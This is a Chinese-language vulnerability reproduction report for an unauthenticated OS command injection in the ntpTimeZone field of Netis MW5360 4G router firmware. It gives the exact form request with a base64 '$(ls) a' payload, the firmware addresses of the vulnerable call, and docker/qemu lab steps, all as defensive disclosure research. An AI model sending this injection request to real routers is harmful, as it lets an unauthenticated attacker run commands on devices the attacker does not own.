# VULN-mw5360-80-cmdinj-ntptimezone —— Netis MW5360 V1.0.1.7563 未授权 ntpTimeZone 命令注入（cscripts time.sh）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：厂商 `/bin/script/*.sh` 全是指向 `/bin/script/cscripts`（MIPS32-LE ELF，173.2 KB）的
  符号链接。`time.sh` 分支 `call_time`（0x412ea0）读取 MIB 的 `ntpTimeZone`（oid 0x170，
  8 字节字符串），先 `strchr(buf, ' ')` 在第一个空格处截断并在找到空格时执行
  `RunSystemCmd("echo \"UTC%s\" >/etc/TZ", ..., buf)`（0x412f88，`time.c` 行 0x20）。
  `%s` 位于**双引号**内，但命令替换 `$(...)` / 反引号在双引号中仍由 `/bin/sh` 求值，
  因此 7 字节以内的载荷即可执行任意命令并把输出写进 `/etc/TZ`（指向 `/var/TZ`）——
  **CWE-78**（OS Command Injection）。
- 入口：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `time_set=1&ntpEnabled=1&ntpTimeZone=JChscykgYQ%3D%3D&ntpServIp=1.1.1.1`
  （`ntpTimeZone` 是 type 0x10 字段，表单里提交 payload 的 base64；`JChscykgYQ==` 解码为
  `$(ls) a`，末尾空格触发 strchr 分支、截断后送进 echo 的串是 `$(ls)`）。
  `skk_set` → `loop_set` 把值写进 MIB oid 0x170；同一张 setter 表的 `time_set` 表项随后调
  `time_call`（0x41493c）→ `RunSystemCmd("/bin/script/time.sh")`（0x414970，skk_set.c 行 0x356）。
  全程不带 Cookie，`skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState` 返回
  `"login_flag":"0"`。
- 证据：
  - `evidence/VULN-mw5360-80-cmdinj-ntptimezone.pcap` —— 84 帧，47044 字节，sha256
    `1da3b4cb608e62cd95205de0bf7f244ba80b269910f721ec26cd58d7dc0f3c56`，
    本次运行 nonce `RV-9f19fa42f0db5fbd4f0b94fc`（PCAP 原始字节中出现 4 次，HTTP 请求头
    `X-Repro-Nonce` 携带；8 字节字段放不下 nonce，故 nonce 不进入载荷）
  - `poc/vuln-mw5360-80-cmdinj-ntptimezone.py` —— 独立可跑，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**
  （网络可达、无需认证、无需交互；命令以 cgi 进程身份在路由器上执行）

## 2. 前置条件与边界

- **无需认证**：PoC 从始至终不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`。`skk_set.cgi` 在默认 MIB 下的未授权可达性与 VULN-mw5360-11、34 一致。
- **无需非默认配置**：容器出厂状态即可触发。
- **字段长度与格式约束**：`ntpTimeZone` 是 8 字节字符串（mib_table：oid 0x170，type 0x10，
  pMib+0x11f0，size 8，含结尾 NUL），可用载荷最多 7 个字符；且 `call_time` 用
  `strchr(buf, ' ')` 找第一个空格（0x412f44），找不到空格时直接跳过 `echo` 分支（0x412f54），
  所以载荷后必须带一个空格。PoC 用 `$(ls) a`（7 字节）：截断后 `$(ls)` 由 `/bin/sh` 求值，
  `echo "UTC$(ls)" >/etc/TZ` 把根目录列表写入 `/var/TZ`。
- **与 VULN-mw5360-34 的区别**：两者同在 `time.sh`，但 **字段不同**（VULN-34 是 oid 0x171
  `ntpServIp`，本项是 oid 0x170 `ntpTimeZone`）且 **sink 不同**（VULN-34 是 0x4130f0 的
  `ntp -s -z %d -i 5 -h %s &`，本项是 0x412f88 的 `echo "UTC%s" >/etc/TZ`）。只修
  `ntpServIp`（VULN-34）不会修掉本项。
- **lab 的 binfmt 限制（lab 特有，必须披露）**：本镜像容器里 vendor `time.sh`（cscripts 的
  ELF，`e_ident[8]=1`）不能被 `/bin/sh` 直接 exec —— qemu-mipsel 的 binfmt_misc magic 要求
  `e_ident[8]=0`，netis.cgi 的 `RunSystemCmd("/bin/script/time.sh")` 在本 lab 里以
  exec-format 错误失败。PoC 因此用

      docker exec <容器> /hostbin/busybox timeout 15 \
          /qemu-mipsel-static /bin/script/time.sh

  直接执行同一个厂商脚本（与 `time_call` 0x41493c 里 `RunSystemCmd("/bin/script/time.sh")`
  的调用等价）。容器通过 `docker ps --format '{{.Names}} {{.Ports}}'` 按端口反查得到；
  这是 lab 的观测/触发手段，不是攻击面的一部分。
- **非载荷证据的说明**：8 字节字段无法放入 nonce，故 nonce 只出现在 HTTP 头（PCAP 内），
  命令执行证据是 `/var/TZ` 内容（`$(ls)` 的目录列表）。
- **影响边界**：命令以 netis.cgi 的进程身份运行（lab 里为 root / nobody 的 cgi 进程），
  可读/写文件、启动进程；PoC 仅以 `ls` 的输出作为可观测证据，没有做 UID 或远程回连断言。

## 3. 复现环境

- 镜像：`docker images` 自发现 `netis-mw5360:1.0.1.7563`
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 固件：Netis MW5360 V1.0.1.7563，`/bin/netis.cgi` sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`；
  `/bin/script/time.sh` → `cscripts`，`/etc/TZ` → `/var/TZ`
- 容器启动：

      docker run -itdP --name mw5360_w7d <镜像>
      PORT=$(docker port mw5360_w7d 80/tcp | sed 's/.*://')

- 验证器：`repro-verify.sh`（dumpcap 在 `lo0` 上按 `--capture-port $PORT` 被动抓包）
- 依赖：python3 标准库；docker CLI（lab 内 `docker exec` 触发 `/qemu-mipsel-static`）

## 4. 可重跑步骤

    cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
    export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH
    docker rm -f mw5360_w7d >/dev/null 2>&1
    IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
    docker run -itdP --name mw5360_w7d "$IMG"
    PORT=$(docker port mw5360_w7d 80/tcp | sed 's/.*://')
    REPRO_NONCE=RV-9f19fa42f0db5fbd4f0b94fc \
      python3 poc/vuln-mw5360-80-cmdinj-ntptimezone.py --target http://127.0.0.1:$PORT
    bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-80-cmdinj-ntptimezone.py \
      --target http://127.0.0.1:$PORT --cve VULN-mw5360-80-cmdinj-ntptimezone \
      --iface lo0 --capture-port $PORT --max-secs 30

## 5. 判定依据

- 静态：
  - `call_time` 0x412ea0：`apmib_get(0x16f,...)` 0x412f08、`apmib_get(0x170, tz_buf)` 0x412f1c、
    `apmib_get(0x171, srv_buf)` 0x412f30；`strchr(tz_buf, ' ')` 0x412f44；`*p = 0` 0x412f60；
    `RunSystemCmd("echo \"UTC%s\" >/etc/TZ", "time.c", "call_time", 0x20, tz_buf)` 0x412f88。
  - MIB 描述表（libapmib.so）：oid 0x170 `ntpTimeZone`，type 0x10，偏移 0x11f0，size 8。
  - `skk_set` 的 `time_set` 表项 → `time_call` 0x41493c → `RunSystemCmd("/bin/script/time.sh")` 0x414970。
- 动态（本次运行 PCAP 绑定）：
  - 帧数 84，字节数 47044，sha256 `1da3b4cb608e62cd95205de0bf7f244ba80b269910f721ec26cd58d7dc0f3c56`，
    nonce `RV-9f19fa42f0db5fbd4f0b94fc` 在 PCAP 原始字节中出现 4 次。
  - `skk_set.cgi` 响应 `["SUCCESS"]`；`skk_get.cgi` `app=time` 回显
    `"ntpTimeZone":"JChscykgYQ=="`（证明字段即 oid 0x170）。
  - 触发后容器内 `/var/TZ` 内容首行为 `UTCbin`，随后是 `dev`、`entry.sh`、`etc`、`home`、
    `hostbin`、`lib`、`root`、`tmp`、`usr`、`web` 等目录列表（`$(ls)` 的输出）。
  - 触发前对照：良性值 `UTC+8 x` 使 `/var/TZ` 恰为 `UTCUTC+8\n`（正常 echo，无命令执行）；
    载荷写入但未跑 `time.sh` 时 `/var/TZ` 不变。

## 6. 对照表

| 步骤 | 输入 | 观测 | 结论 |
|---|---|---|---|
| 未认证 | 无 Cookie GET routerState | HTTP 200 `"login_flag":"0"` | 免认证可达 |
| 对照 1（良性） | `ntpTimeZone=base64("UTC+8 x")` + 跑 time.sh | `/var/TZ` == `UTCUTC+8\n` | echo 正常工作，无命令执行 |
| 对照 2（存而不触发） | `ntpTimeZone=base64("$(ls) a")`，不跑 time.sh | `/var/TZ` 仍为 `UTCUTC+8\n` | 载荷未执行前无副作用 |
| 回读 | `skk_get.cgi?app=time` | `"ntpTimeZone":"JChscykgYQ=="` | 字段绑定 oid 0x170 |
| 触发 | 跑 `time.sh`（qemu-mipsel-static） | `/var/TZ` 以 `UTCbin\ndev\n...\nweb\n` 开头 | `$(ls)` 被 shell 求值（CWE-78 成立） |

## 7. 没测/边界

- 未在真机（非 qemu-user lab）上验证；lab 里 vendor 脚本由 qemu-mipsel-static 直接拉起
  （原因见 §2 的 binfmt 说明）。
- 载荷仅 7 字节，未尝试把命令输出回传到网络、写任意文件、反弹 shell；这些在真实设备上
  对该注入点同样可行，但本报告只证明 `$(ls)` 的求值与输出落盘。
- 未对 `ntpTimeZone` 超长 base64 值做 MIB 结构溢出测试（type 0x10 的 Base64decode→strcpy
  路径可能有独立问题，属于另一条未验证的方向，不计入本项）。
- 未验证被注入命令在真实设备的 TZ 解析副作用（`/etc/TZ` 被覆盖后 libc 时区字符串非法）。

## 8. 参考

- 厂商固件 rootfs：`/bin/script/cscripts`（time.sh → cscripts），`/bin/script/time.sh` 符号链接
- libapmib.so MIB 描述表：oid 0x170 `ntpTimeZone`
- 插件验证器：`repro-verify.sh`（严格 PASS + nonce 绑定）
